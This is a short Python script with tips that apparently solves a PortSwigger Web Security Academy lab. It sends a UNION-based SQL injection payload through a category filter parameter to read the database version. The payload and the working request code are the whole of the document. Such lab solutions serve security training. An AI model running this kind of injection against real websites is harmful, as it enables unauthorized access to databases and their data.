"""
! Note: Dont forget to give space before and after -- in the payload
! Always check how many columns are being returned by the original query.
In this case, there are two columns, so we need to return two columns in our payload as well. We can use NULL for any columns that we don't care about.
"""

import requests

session = requests.session()
base_url = 'https://0aaf00e9031ab42880998013006000c0.web-security-academy.net/'
payload = "Gifts' UNION SELECT @@version, NULL -- "
response = session.get(base_url + 'filter?category=' + payload)
print(response.text)